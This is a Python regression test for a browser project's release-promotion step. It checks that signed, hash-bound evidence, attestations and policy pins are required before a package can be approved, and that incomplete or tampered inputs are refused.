#!/usr/bin/env python3
# SPDX-License-Identifier: MPL-2.0
"""OB6-13 regression: promotion to the consumer channel is a real boundary.

Before this, build/scripts/sign.sh took an artifact path and a key handle and
build/scripts/make-apt-repo.sh took a pool directory. Neither consumed the
candidate's evidence, so whoever held the release key could sign and publish a
package whose mandatory runtime gates had never run — the release checklist was
documentation, not a control.

Every case below drives build/scripts/promote_candidate.py, the decision the
promote.sh boundary makes, and asserts it REFUSES: absent evidence, a non-PASS
status, evidence from a different candidate, a gate satisfied by the wrong kind
of evidence (a unit test standing in for an installed-candidate observation), an
unauthenticated attestation, a dev-only descriptor, a mismatched hash and a short
signing-key id. The happy path must still approve, or the boundary would just be
a wall.
"""
from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "build" / "scripts"))
import build_provenance as bp  # noqa: E402
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "release"))
import chain_fixture  # noqa: E402
import deb_fixture  # noqa: E402
PROMOTE = ROOT / "build" / "scripts" / "promote_candidate.py"
MANDATORY = ROOT / "release" / "mandatory-gates.json"
KEY = "A" * 40

checks = 0
failures: list[str] = []


def check(cond: bool, msg: str) -> None:
    global checks
    checks += 1
    print(("  ok: " if cond else "  FAIL: ") + msg)
    if not cond:
        failures.append(msg)


# A SIGNED build attestation, as the trusted build + sign step would leave it. The
# promotion step re-verifies this; the descriptor's own booleans are not evidence.
ATT: dict = {}
CHAIN: dict = {}   # a REAL .deb with its signed archive + deb inventories (deb_fixture.make_chain)


def make_attestation(base: Path, *, chain: bool = True, mutate=None) -> dict:
    home = base / "gnupg"; home.mkdir(mode=0o700)
    env = {**os.environ, "GNUPGHOME": str(home)}
    gpg = ["gpg", "--batch", "--yes", "--pinentry-mode", "loopback", "--passphrase", ""]
    subprocess.run(gpg + ["--quick-gen-key", "Promotion Test <p@example.invalid>", "ed25519", "sign", "never"],
                   env=env, capture_output=True, check=True)
    out = subprocess.run(["gpg", "--list-keys", "--with-colons"], env=env, capture_output=True, text=True).stdout
    fpr = next(l.split(":")[9] for l in out.splitlines() if l.startswith("fpr:"))
    ring = base / "approved.gpg"
    ring.write_bytes(subprocess.run(["gpg", "--export", fpr], env=env, capture_output=True).stdout)
    dist = base / "dist"
    (dist / "defaults" / "pref").mkdir(parents=True); (dist / "distribution").mkdir()
    (dist / "openbook").write_bytes(b"\x7fELFx"); (dist / "libxul.so").write_bytes(b"\x7fELFy")
    (dist / "application.ini").write_text("[App]\nBuildID=20260916172247\n")
    (dist / "openbook.cfg").write_text("//x\n")
    (dist / "defaults" / "pref" / "autoconfig.js").write_text("//y\n")
    (dist / "distribution" / "policies.json").write_text("{}")
    extra = (chain_fixture.generate_kwargs(upstream_version="156.0") if chain
             else {"repo_root": str(ROOT), "upstream_source_sha256": "a" * 64})
    prov = bp.generate(str(dist), ob_version="156.0-1", upstream_version="156.0",
                       source_revision="b" * 40, **extra,
                       builder="test-builder", build_flags=["ac_add_options --x"])
    if mutate:
        mutate(prov)
    path = base / "openbook-build-provenance.json"
    path.write_text(json.dumps(prov))
    subprocess.run(gpg + ["--armor", "--detach-sign", "-u", fpr, "-o", str(path) + ".asc", str(path)],
                   env=env, capture_output=True, check=True)
    return {"path": path, "fpr": fpr, "keyring": ring, "sha": hashlib.sha256(path.read_bytes()).hexdigest(),
            "home": home, "env": env}


def make_attestation_key(base: Path) -> str:
    """Fingerprint of an unrelated key (the 'not the approved key' control)."""
    base.mkdir()
    env = {**os.environ, "GNUPGHOME": str(base)}
    os.chmod(base, 0o700)
    subprocess.run(["gpg", "--batch", "--pinentry-mode", "loopback", "--passphrase", "",
                    "--quick-gen-key", "Other <o@example.invalid>", "ed25519", "sign", "never"],
                   env=env, capture_output=True, check=True)
    out = subprocess.run(["gpg", "--list-keys", "--with-colons"], env=env, capture_output=True, text=True).stdout
    return next(l.split(":")[9] for l in out.splitlines() if l.startswith("fpr:"))


def utc(delta_seconds: int = 0) -> str:
    import datetime as _dt
    return (_dt.datetime.now(_dt.timezone.utc) + _dt.timedelta(seconds=delta_seconds)).strftime("%Y-%m-%dT%H:%M:%SZ")


def endorse(path: Path, att: dict, fpr: str | None = None, env: dict | None = None) -> None:
    """Detached signature by the evidence key (what an evidence producer does)."""
    subprocess.run(["gpg", "--batch", "--yes", "--pinentry-mode", "loopback", "--passphrase", "", "--armor",
                    "--detach-sign", "-u", fpr or att["fpr"], "-o", str(path) + ".asc", str(path)],
                   env=env or att["env"], capture_output=True)


def good_pin_currency(version: str = "156.0", **over) -> dict:
    d = {"manifest_kind": "openbook-pin-currency", "schema": 1, "pin": version, "latest": version,
         "status": "PASS", "checked_at": utc(-60), "source": "https://example.invalid/firefox_versions.json",
         "index_sha256": "ab" * 32}
    d.update(over)
    return d


def run(tmp: Path, *, descriptor: dict, evidence: dict, candidate: bytes | None = None,
        signing_key: str = KEY, version: str | None = "156.0-1", mandatory: Path | dict | None = None,
        provenance: bool = True, att: dict | None = None, extra: list | None = None,
        cand_name: str = "openbook-156.0-1-linux-x64.deb", sign_evidence: bool = True,
        pin_currency: dict | None | str = "default", sign_pin_currency: bool = True,
        evidence_signer: str | None = None, evidence_signed_by: tuple | None = None,
        pins: Path | None = None, inventories: bool = True,
        extra_evidence: dict | None = None) -> subprocess.CompletedProcess:
    att = att or ATT
    cand = tmp / cand_name
    cand.write_bytes(CHAIN["deb"].read_bytes() if candidate is None else candidate)
    (tmp / "d.json").write_text(json.dumps(descriptor))
    if "generated_utc" not in evidence and evidence.get("manifest_kind"):
        evidence = {**evidence, "generated_utc": utc(-30)}
    (tmp / "e.json").write_text(json.dumps(evidence))
    for stale in ("e.json.asc", "pc.json.asc"):
        (tmp / stale).unlink(missing_ok=True)
    if sign_evidence:
        if evidence_signed_by:
            endorse(tmp / "e.json", att, fpr=evidence_signed_by[0], env=evidence_signed_by[1])
        else:
            endorse(tmp / "e.json", att)
    argv = [sys.executable, str(PROMOTE), "--candidate", str(cand),
            "--descriptor", str(tmp / "d.json"), "--evidence", str(tmp / "e.json"),
            "--signing-key", signing_key,
            *(["--version", version] if version is not None else []),
            "--out", str(tmp / "approval.json"),
            "--approved-keyring", str(att["keyring"]), "--provenance-key", att["fpr"],
            *([] if evidence_signer == "" else ["--evidence-signer", evidence_signer or att["fpr"]])]
    if pins is not None or mandatory is not None:
        # R3-02: policy/scope/pins are not production inputs; a test run says so (and is NON-PROMOTABLE).
        argv += ["--dev-override-inputs"]
        if mandatory is not None:
            argv += ["--mandatory", str(mandatory)]
        if pins is not None:
            argv += ["--policy-pins", str(pins)]
    if cand_name.endswith(".deb") and (extra is None or "--no-inventories" not in extra) and inventories:
        argv += ["--package-inventory", str(CHAIN["inventory"]), "--deb-inventory", str(CHAIN["deb_inventory"])]
    if extra and "--no-inventories" in extra:
        extra = [x for x in extra if x != "--no-inventories"]
    if extra_evidence is not None:
        e2 = {**extra_evidence, "generated_utc": utc(-30)} if extra_evidence.get("manifest_kind") else extra_evidence
        (tmp / "e2.json").write_text(json.dumps(e2))
        (tmp / "e2.json.asc").unlink(missing_ok=True)
        endorse(tmp / "e2.json", att)
        argv += ["--evidence", str(tmp / "e2.json")]
    if pin_currency is not None:
        pcd = good_pin_currency() if pin_currency == "default" else pin_currency
        (tmp / "pc.json").write_text(json.dumps(pcd))
        if sign_pin_currency:
            endorse(tmp / "pc.json", att)
        argv += ["--pin-currency", str(tmp / "pc.json")]
    if provenance:
        argv += ["--provenance", str(att["path"])]
    return subprocess.run(argv + (extra or []), capture_output=True, text=True)


def good_descriptor(digest: str) -> dict:
    return {
        "manifest_kind": "openbook-package-manifest",
        "archive": "openbook-156.0-1-linux-x64.deb",
        "version": "156.0-1",
        "content_sha256": digest,
        "source_revision": "b" * 40,
        "build_id": "20260916172247",
        "classification": "release",
        "dev_only": False,
        "upstream": {"product": "firefox", "version": "156.0"},
        "build_provenance": {"verified": True, "authenticated_signature": True,
                             "attestation_sha256": ATT.get("sha"),
                             "package_inventory_sha256": CHAIN.get("inventory_sha"),
                             "deb_inventory_sha256": CHAIN.get("deb_inventory_sha")},
    }


def good_evidence(digest: str) -> dict:
    policy = json.loads(MANDATORY.read_text())
    gates = []
    for gid, rule in policy["gates"].items():
        row = {"id": gid, "status": "PASS", "kind": sorted(rule["allowed_kinds"])[0],
               "candidate_sha256": digest}
        if rule.get("requires_source_identity"):
            row.update(source_revision="b" * 40, source_tree_dirty=False)
        gates.append(row)
    return {"manifest_kind": "openbook-evidence-manifest", "source_revision": "b" * 40, "gates": gates}


def build_tar_with_extra(arc: Path) -> bytes:
    import io, tarfile, tempfile as _t
    with _t.TemporaryDirectory() as d:
        out = Path(d) / "x.tar.xz"
        with tarfile.open(arc) as src, tarfile.open(out, "w:xz") as dst:
            for ti in src:
                dst.addfile(ti, src.extractfile(ti) if ti.isreg() else None)
            ti = tarfile.TarInfo("firefox/libevil.so"); ti.size = 4; ti.mode = 0o644
            dst.addfile(ti, io.BytesIO(b"evil"))
        return out.read_bytes()


def main() -> int:
    for tool in ("gpg", "gpgv"):
        if shutil.which(tool) is None:
            print(f"BLOCKED: {tool} unavailable; promotion re-verifies the attestation signature (not a pass)")
            return 77
    if shutil.which("dpkg-deb") is None:
        print("BLOCKED: dpkg-deb unavailable; a .deb candidate cannot be built (not a pass)")
        return 77
    with tempfile.TemporaryDirectory(prefix="openbook-promote-") as td:
        tmp = Path(td)
        ATT.update(make_attestation(tmp / "att") if (tmp / "att").mkdir() is None else {})
        CHAIN.update(deb_fixture.make_chain(tmp / "chain", ATT))
        digest = CHAIN["deb_sha"]

        # ---- the happy path must approve ----------------------------------
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=good_evidence(digest))
        check(cp.returncode == 0, f"a complete, hash-bound candidate is approved ({cp.stderr.strip()[:90]})")
        if cp.returncode == 0:
            appr = json.loads((tmp / "approval.json").read_text())
            check(appr["approval_kind"] == "openbook-candidate-approval", "an approval descriptor is emitted")
            check(appr["candidate"]["sha256"] == digest, "the approval names the exact candidate hash")
            check(appr["signing_identity"] == KEY, "the approval pins the approved signing identity")
            check(len(appr["mandatory_gates"]) == len(json.loads(MANDATORY.read_text())["gates"]),
                  "the approval records every mandatory gate it checked")

        # ---- refusals -------------------------------------------------------
        def refuses(label: str, **kw) -> None:
            cp = run(tmp, **kw)
            check(cp.returncode == 1, f"REFUSES {label}")

        ev = good_evidence(digest)

        missing = {"gates": [g for g in ev["gates"] if g["id"] != "independent-egress-capture"]}
        refuses("a missing mandatory gate", descriptor=good_descriptor(digest), evidence=missing)

        for bad_status in ("FAIL", "SKIPPED", "NOT_RUN", "NOT-RUN", "BLOCKED", "PARTIAL", "INCOMPLETE"):
            broken = json.loads(json.dumps(ev))
            for g in broken["gates"]:
                if g["id"] == "independent-egress-capture":
                    g["status"] = bad_status
            refuses(f"a mandatory gate whose status is {bad_status}",
                    descriptor=good_descriptor(digest), evidence=broken)

        stale = json.loads(json.dumps(ev))
        for g in stale["gates"]:
            if g["id"] == "installed-candidate-launch":
                g["candidate_sha256"] = "c" * 64
        refuses("evidence produced against a DIFFERENT candidate", descriptor=good_descriptor(digest),
                evidence=stale)

        unbound = json.loads(json.dumps(ev))
        for g in unbound["gates"]:
            if g["id"] == "installed-candidate-launch":
                g.pop("candidate_sha256")
        refuses("a gate that records no candidate hash at all", descriptor=good_descriptor(digest),
                evidence=unbound)

        wrong_kind = json.loads(json.dumps(ev))
        for g in wrong_kind["gates"]:
            if g["id"] == "independent-egress-capture":
                g["kind"] = "unit"
        refuses("a unit test standing in for an installed-candidate gate",
                descriptor=good_descriptor(digest), evidence=wrong_kind)

        # The pre-ship gates of the shipped extensions are required exactly like the rest
        # (ADR-0041 item 3). Pinned per gate id, so narrowing the derived set, or treating
        # these two rows more leniently than the others, fails here (ADR-0057).
        for gid in ("proxy-live-leak-capture", "ai-provider-integration"):
            def with_row(change, _gid=gid):
                doc = json.loads(json.dumps(ev))
                doc["gates"] = [g for g in (change(g) if g["id"] == _gid else g for g in doc["gates"]) if g is not None]
                return doc
            check(any(g["id"] == gid and g["status"] == "PASS" and g["kind"] == "installed-candidate"
                      for g in ev["gates"]), f"(setup) the approved evidence carries a PASS installed-candidate row for {gid}")
            refuses(f"evidence with no {gid} row", descriptor=good_descriptor(digest), evidence=with_row(lambda g: None))
            for bad_status in ("BLOCKED", "FAIL", "NOT_RUN"):
                refuses(f"{gid} recorded {bad_status}", descriptor=good_descriptor(digest),
                        evidence=with_row(lambda g, b=bad_status: {**g, "status": b}))
            refuses(f"{gid} observed on ANOTHER artifact", descriptor=good_descriptor(digest),
                    evidence=with_row(lambda g: {**g, "candidate_sha256": "c" * 64}))
            refuses(f"{gid} with no candidate hash", descriptor=good_descriptor(digest),
                    evidence=with_row(lambda g: {k: v for k, v in g.items() if k != "candidate_sha256"}))
            for kind in ("unit", "fixture-integration"):
                refuses(f"{gid} satisfied by {kind} evidence (only an installed-candidate observation counts)",
                        descriptor=good_descriptor(digest), evidence=with_row(lambda g, k=kind: {**g, "kind": k}))

        d = good_descriptor(digest); d["classification"] = "developer-preview"
        refuses("a dev-only classification", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["dev_only"] = True
        refuses("a descriptor flagged dev_only", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["build_provenance"] = {"verified": False,
                                                              "authenticated_signature": False}
        refuses("an unauthenticated build attestation", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["build_provenance"] = {"verified": True,
                                                              "authenticated_signature": False}
        refuses("a 'verified' attestation with no authenticated signature", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["content_sha256"] = "d" * 64
        refuses("a descriptor describing a different artifact", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["source_revision"] = ""
        refuses("a descriptor with null provenance", descriptor=d, evidence=ev)

        d = good_descriptor(digest); d["version"] = "155.0.1-1"
        refuses("a version mismatch", descriptor=d, evidence=ev)

        # ---- review finding 4 / angle 4 F3: the evaluator must not be satisfiable by an
        # empty or lax policy, a sloppy status, a missing version, or unbound evidence ----
        for label, pol in (("an empty gates policy", {"gates": {}}),
                           ("a policy with no gates key", {"manifest_kind": "x"}),
                           ("a policy whose gates is not an object", {"gates": []})):
            cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, mandatory=pol)
            check(cp.returncode == 1, f"REFUSES {label} (an empty loop would approve anything)")

        lax = json.loads(MANDATORY.read_text())
        first = next(iter(lax["gates"]))
        lax["gates"][first].pop("allowed_kinds")
        wk = json.loads(json.dumps(ev))
        for g in wk["gates"]:
            if g["id"] == first:
                g["kind"] = "unit"
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=wk, mandatory=lax)
        check(cp.returncode == 1, "REFUSES a gate rule with no allowed_kinds (any kind would satisfy it)")

        for odd in ("pass", "Pass", "MAYBE", "OK", "", "PASSED"):
            sloppy = json.loads(json.dumps(ev))
            for g in sloppy["gates"]:
                if g["id"] == "independent-egress-capture":
                    g["status"] = odd
            refuses(f"a gate whose status is {odd!r}, which is not exactly PASS",
                    descriptor=good_descriptor(digest), evidence=sloppy)

        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, version=None)
        check(cp.returncode == 2, "REFUSES a missing --version (an empty one skips the version check)")

        unrev = json.loads(json.dumps(ev)); unrev.pop("source_revision")
        refuses("evidence that names no source revision", descriptor=good_descriptor(digest),
                evidence=unrev)
        other_rev = json.loads(json.dumps(ev)); other_rev["source_revision"] = "e" * 40
        refuses("evidence produced from a DIFFERENT source revision",
                descriptor=good_descriptor(digest), evidence=other_rev)

        # Two evidence documents that disagree ONLY on kind: the last one used to win,
        # so a unit test could stand in for an installed-candidate gate by being first.
        weak = json.loads(json.dumps(ev))
        for g in weak["gates"]:
            if g["id"] == "independent-egress-capture":
                g["kind"] = "unit"
        for order, (a, b) in (("bad first", (weak, ev)), ("good first", (ev, weak))):
            cp = run(tmp, descriptor=good_descriptor(digest), evidence=a, extra_evidence=b)
            check(cp.returncode == 1, f"REFUSES evidence documents that differ only in kind ({order})")

        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, signing_key=KEY[:16])
        check(cp.returncode == 2, "REFUSES a short (16-hex) signing-key id")


        # ---- F2: the required set, the policy, and the attestation ------------
        policy = json.loads(MANDATORY.read_text())
        scope = json.loads((ROOT / "release" / "scope-manifest.json").read_text())
        shipped_gates = sorted({g for c in scope["preview"]["components"]["included"]
                                for g in (c.get("acceptance_gates") or [])})
        check(shipped_gates and all(g in policy["gates"] for g in shipped_gates),
              f"every acceptance gate of a shipped component has a rule in mandatory-gates.json ({shipped_gates})")
        for gid in shipped_gates:
            miss = {"gates": [g for g in ev["gates"] if g["id"] != gid]}
            refuses(f"evidence missing the scope-derived gate {gid} (a retained feature ships only after its live gate)",
                    descriptor=good_descriptor(digest), evidence=miss)

        def with_policy(name: str, doc: dict) -> Path:
            q = tmp / name
            q.write_text(json.dumps(doc))
            return q

        for label, doc in (("an EMPTY mandatory-gate policy", {"gates": {}}),
                           ("a policy with no 'gates' key", {"manifest_kind": "openbook-mandatory-gates"}),
                           ("a rule with no allowed_kinds",
                            {"gates": {**policy["gates"], "installed-candidate-launch": {"why": "x"}}}),
                           ("a rule with an empty allowed_kinds list",
                            {"gates": {**policy["gates"], "installed-candidate-launch": {"allowed_kinds": []}}})):
            cp = run(tmp, descriptor=good_descriptor(digest), evidence={"gates": []} if "EMPTY" in label else ev,
                     mandatory=with_policy("pol.json", doc))
            check(cp.returncode == 1, f"REFUSES {label} (rc={cp.returncode})")
        # a policy that omits a gate the scope ships
        pol2 = {"gates": {k: v for k, v in policy["gates"].items() if k != "proxy-live-leak-capture"}}
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, mandatory=with_policy("pol2.json", pol2))
        check(cp.returncode == 1, f"REFUSES a policy with no rule for a shipped component's gate (rc={cp.returncode})")

        # the approval records WHAT it was decided against
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev)
        appr = json.loads((tmp / "approval.json").read_text())
        want_ids = sorted(set(policy["gates"]) | set(shipped_gates))
        check(appr.get("required_gate_ids") == want_ids, "the approval records the exact required gate-id set")
        check(appr.get("policy_sha256") == hashlib.sha256(MANDATORY.read_bytes()).hexdigest(),
              "the approval records the policy hash")
        check(appr.get("scope_manifest_sha256") == hashlib.sha256((ROOT / "release" / "scope-manifest.json").read_bytes()).hexdigest(),
              "the approval records the scope-manifest hash")
        check(set(appr.get("evidence_sha256", {})) == {"e.json"}, "the approval records the evidence document hashes")
        check({g["id"] for g in appr["mandatory_gates"]} == set(want_ids),
              "the approval's gate list is the full required set")

        # self-asserted booleans are not evidence: re-verification, not trust
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, provenance=False)
        check(cp.returncode == 1, f"REFUSES when no attestation is supplied to re-verify, though the descriptor claims it (rc={cp.returncode})")
        d = good_descriptor(digest); d["archive"] = ""
        refuses("a descriptor with an EMPTY archive name", descriptor=d, evidence=ev)
        d = good_descriptor(digest); d["build_provenance"]["attestation_sha256"] = "e" * 64
        refuses("a descriptor naming a different attestation", descriptor=d, evidence=ev)
        # an attestation whose signature does not verify
        bad_att = dict(ATT); (tmp / "bad").mkdir()
        shutil.copy(ATT["path"], tmp / "bad" / "openbook-build-provenance.json")
        shutil.copy(str(ATT["path"]) + ".asc", tmp / "bad" / "openbook-build-provenance.json.asc")
        doc = json.loads((tmp / "bad" / "openbook-build-provenance.json").read_text())
        doc["builder"] = "someone-else"
        (tmp / "bad" / "openbook-build-provenance.json").write_text(json.dumps(doc))
        bad_att["path"] = tmp / "bad" / "openbook-build-provenance.json"
        d = good_descriptor(digest)
        d["build_provenance"]["attestation_sha256"] = hashlib.sha256(bad_att["path"].read_bytes()).hexdigest()
        cp = run(tmp, descriptor=d, evidence=ev, att=bad_att)
        check(cp.returncode == 1 and "signature" in cp.stderr,
              f"REFUSES an attestation edited after signing, even when the descriptor names it (rc={cp.returncode})")
        # an attestation signed by a key that is not the approved one
        other = make_attestation_key(tmp / "other")
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, att={**ATT, "fpr": other})
        check(cp.returncode == 1, f"REFUSES an attestation not signed by the approved key (rc={cp.returncode})")
        # A SIGNED-but-weaker attestation (the signature verifies; the record itself is
        # not release-grade) must not promote: strictness is enforced where the record
        # is CONSUMED, not only where it was emitted.
        def weaker(label, fn=None, chain=True):
            wd = tmp / f"weak-{abs(hash(label))}"; wd.mkdir()
            att2 = make_attestation(wd, chain=chain, mutate=fn)
            d2 = good_descriptor(digest)
            d2["build_provenance"]["attestation_sha256"] = att2["sha"]
            cp2 = run(tmp, descriptor=d2, evidence=ev, att=att2)
            check(cp2.returncode == 1 and "release-grade" in cp2.stderr,
                  f"REFUSES a validly SIGNED but weaker attestation: {label} (rc={cp2.returncode}: {cp2.stderr.strip()[-110:]})")
        weaker("no source chain (digest from the environment only)", chain=False)
        weaker("source tree dirty", lambda p: p.update(source_dirty=True))
        weaker("no builder", lambda p: p.update(builder=""))
        weaker("no build flags", lambda p: p.update(build_flags=[]))
        weaker("patch receipt differs from what was applied",
               lambda p: p.update(applied_patches=list(reversed(p["applied_patches"]))))
        weaker("upstream digest differs from the verified archive",
               lambda p: p["upstream"].update(source_sha256="c" * 64))
        # positive control for the same path: the strong attestation still approves
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev)
        check(cp.returncode == 0, "the complete, signed attestation still approves (positive control)")

        # ---- F4: the promotion TRUST MODEL --------------------------------------
        def refuse_text(label, needle, **kw):
            cp = run(tmp, **kw)
            ok = cp.returncode == 1 and needle in cp.stderr
            check(ok, f"REFUSES {label} (rc={cp.returncode}; wanted {needle!r}; got {cp.stderr.strip()[-130:]!r})")

        desc = good_descriptor(digest)
        # 1. an arbitrary weaker policy on the command line cannot redefine production approval
        weak_policy = json.loads(MANDATORY.read_text())
        del weak_policy["gates"]["signed-update-n-to-n1"]
        wp = with_policy("weak-but-valid.json", weak_policy)
        refuse_text("a well-formed but WEAKER policy file (one gate removed): not the reviewed digest",
                    "reviewed digest", descriptor=desc, evidence=ev, mandatory=wp)
        refuse_text("a policy edited by one byte", "reviewed digest", descriptor=desc, evidence=ev,
                    mandatory=with_policy("edited.json", {**json.loads(MANDATORY.read_text()), "description": "edited"}))
        refuse_text("no pins file at all", "policy-pins", descriptor=desc, evidence=ev, pins=tmp / "nonexistent-pins.json")
        weak_pins = {"manifest_kind": "openbook-policy-pins", "schema_version": 1,
                     "mandatory_gates_sha256": hashlib.sha256(wp.read_bytes()).hexdigest(),
                     "scope_manifest_sha256": hashlib.sha256((ROOT / "release" / "scope-manifest.json").read_bytes()).hexdigest()}
        (tmp / "weak-pins.json").write_text(json.dumps(weak_pins))
        cp = run(tmp, descriptor=desc, evidence=ev, mandatory=wp, pins=tmp / "weak-pins.json")
        check(cp.returncode == 0, "(documented limit) a weaker policy WITH matching pins is accepted by the decision step: "
                                  "the pins file is a review control, and make-apt-repo.sh checks the CHECKOUT's pins, "
                                  "so such an approval cannot publish")
        pins_doc = json.loads((ROOT / "release" / "policy-pins.json").read_text())
        check(pins_doc["mandatory_gates_sha256"] == hashlib.sha256(MANDATORY.read_bytes()).hexdigest()
              and pins_doc["scope_manifest_sha256"] == hashlib.sha256((ROOT / "release" / "scope-manifest.json").read_bytes()).hexdigest(),
              "release/policy-pins.json matches the committed policy and scope (drift fails here)")

        # 2. evidence is endorsed by a key, not by a boolean inside it
        refuse_text("evidence with no detached signature", "evidence signer", descriptor=desc, evidence=ev, sign_evidence=False)
        selfasserted = json.loads(json.dumps(ev))
        for g in selfasserted["gates"]:
            g["signature_verified"] = True; g["verified"] = True; g["endorsed"] = True
        selfasserted["signature_verified"] = True
        refuse_text("evidence whose own JSON says signature_verified=true (a Boolean in untrusted JSON is not verification)",
                    "evidence signer", descriptor=desc, evidence=selfasserted, sign_evidence=False)
        stranger_home = tmp / "stranger"; stranger_home.mkdir(mode=0o700)
        stranger_env = {**os.environ, "GNUPGHOME": str(stranger_home)}
        subprocess.run(["gpg", "--batch", "--pinentry-mode", "loopback", "--passphrase", "", "--quick-gen-key",
                        "Stranger <s@example.invalid>", "ed25519", "sign", "never"], env=stranger_env, capture_output=True, check=True)
        sfpr = next(l.split(":")[9] for l in subprocess.run(["gpg", "--list-keys", "--with-colons"], env=stranger_env,
                    capture_output=True, text=True).stdout.splitlines() if l.startswith("fpr:"))
        refuse_text("evidence signed by a key that is not an evidence signer", "evidence signer", descriptor=desc,
                    evidence=ev, evidence_signed_by=(sfpr, stranger_env))
        # tampered after signing: sign, then edit
        cp0 = run(tmp, descriptor=desc, evidence=ev)
        (tmp / "e.json").write_text(json.dumps({**ev, "generated_utc": utc(-30), "note": "edited after signing"}))
        argv_tampered = [sys.executable, str(PROMOTE), "--candidate", str(tmp / "openbook-156.0-1-linux-x64.deb"),
                         "--descriptor", str(tmp / "d.json"), "--evidence", str(tmp / "e.json"),
                         "--package-inventory", str(CHAIN["inventory"]), "--deb-inventory", str(CHAIN["deb_inventory"]),
                         "--signing-key", KEY, "--version", "156.0-1", "--out", str(tmp / "approval.json"),
                         "--approved-keyring", str(ATT["keyring"]), "--provenance-key", ATT["fpr"],
                         "--evidence-signer", ATT["fpr"], "--provenance", str(ATT["path"]),
                         "--pin-currency", str(tmp / "pc.json")]
        cpt = subprocess.run(argv_tampered, capture_output=True, text=True)
        check(cp0.returncode == 0 and cpt.returncode == 1 and "evidence" in cpt.stderr,
              f"REFUSES evidence edited after it was signed (control rc={cp0.returncode}, tampered rc={cpt.returncode})")
        # 3. schema: duplicates, unknown status, malformed hash, wrong document kind
        dup = json.loads(json.dumps(ev)); dup["gates"].append(dict(dup["gates"][0], status="FAIL"))
        refuse_text("a duplicate evidence row for one gate in one document", "duplicate", descriptor=desc, evidence=dup)
        weird = json.loads(json.dumps(ev)); weird["gates"][0]["status"] = "GREEN"
        refuse_text("an unknown status string", "unknown status", descriptor=desc, evidence=weird)
        badhash = json.loads(json.dumps(ev)); badhash["gates"][0]["candidate_sha256"] = "XYZ"
        refuse_text("a malformed candidate_sha256", "not a sha256", descriptor=desc, evidence=badhash)
        refuse_text("a document that is not an evidence manifest", "not an evidence document", descriptor=desc,
                    evidence={"gates": ev["gates"]})
        # 4. freshness
        refuse_text("evidence older than the policy limit", "stale", descriptor=desc,
                    evidence={**ev, "generated_utc": utc(-30 * 86400)})
        refuse_text("evidence with no timestamp", "no valid UTC timestamp", descriptor=desc, evidence={**ev, "generated_utc": "yesterday"})
        refuse_text("evidence timestamped in the future", "future", descriptor=desc, evidence={**ev, "generated_utc": utc(86400)})
        # 5. component results identify their SOURCE inputs
        restamp = json.loads(json.dumps(ev))
        for g in restamp["gates"]:
            if g["id"] == "component-gates":
                g["source_revision"] = "c" * 40     # produced from other source, re-stamped with this candidate's hash
        refuse_text("a component result from a DIFFERENT source revision re-stamped with this candidate's hash",
                    "source inputs", descriptor=desc, evidence=restamp)
        nosrc = json.loads(json.dumps(ev))
        for g in nosrc["gates"]:
            if g["id"] == "component-gates":
                g.pop("source_revision")
        refuse_text("a component result that names no source revision", "source inputs", descriptor=desc, evidence=nosrc)
        dirty = json.loads(json.dumps(ev))
        for g in dirty["gates"]:
            if g["id"] == "component-gates":
                g["source_tree_dirty"] = True
        refuse_text("a component result from a dirty tree", "CLEAN source tree", descriptor=desc, evidence=dirty)
        # 6. upstream freshness (F13) and version binding
        refuse_text("no pin-currency result: BLOCKED, never a pass", "BLOCKED", descriptor=desc, evidence=ev, pin_currency=None)
        refuse_text("an UNSIGNED pin-currency result", "pin-currency result", descriptor=desc, evidence=ev, sign_pin_currency=False)
        refuse_text("a pin-currency FAIL (upstream has a newer stable)", "not PASS", descriptor=desc, evidence=ev,
                    pin_currency=good_pin_currency(status="FAIL", latest="157.0"))
        refuse_text("a PASS for a DIFFERENT pin than the candidate's upstream", "not this candidate's upstream",
                    descriptor=desc, evidence=ev, pin_currency=good_pin_currency("155.0"))
        refuse_text("a stale pin-currency PASS", "stale", descriptor=desc, evidence=ev,
                    pin_currency=good_pin_currency(checked_at=utc(-3 * 86400)))
        refuse_text("a pin-currency PASS from the future", "future", descriptor=desc, evidence=ev,
                    pin_currency=good_pin_currency(checked_at=utc(86400)))
        refuse_text("a pin-currency result with no index hash", "index hash", descriptor=desc, evidence=ev,
                    pin_currency=good_pin_currency(index_sha256=""))
        # editing the version strings does not carry PASS: attestation, descriptor and pin-currency all name 156.0
        dv = good_descriptor(digest); dv["version"] = "157.0-1"; dv["upstream"] = {"product": "firefox", "version": "157.0"}
        cp = run(tmp, descriptor=dv, evidence=ev, version="157.0-1", pin_currency=good_pin_currency("157.0"))
        check(cp.returncode == 1 and "attestation identity" in cp.stderr,
              f"REFUSES a candidate whose version strings were edited to 157.0 while the signed attestation says 156.0 (rc={cp.returncode})")
        appr = None
        cp = run(tmp, descriptor=desc, evidence=ev)
        if cp.returncode == 0:
            appr = json.loads((tmp / "approval.json").read_text())
        check(appr and appr.get("pin_currency_sha256") and appr.get("evidence_signers") == [ATT["fpr"]]
              and appr.get("policy_pins_sha256"), "the approval records the pin-currency hash, evidence signers and pins hash")

        # an archive candidate needs its signed post-packaging inventory
        tar_desc = good_descriptor(hashlib.sha256(b"not-a-real-tar").hexdigest())
        tar_desc["archive"] = "openbook-156.0.en-US.linux-x86_64.tar.xz"; tar_desc["format"] = "tar.xz"
        tar_ev = good_evidence(hashlib.sha256(b"not-a-real-tar").hexdigest())
        cp = run(tmp, descriptor=tar_desc, evidence=tar_ev, candidate=b"not-a-real-tar",
                 cand_name="openbook-156.0.en-US.linux-x86_64.tar.xz")
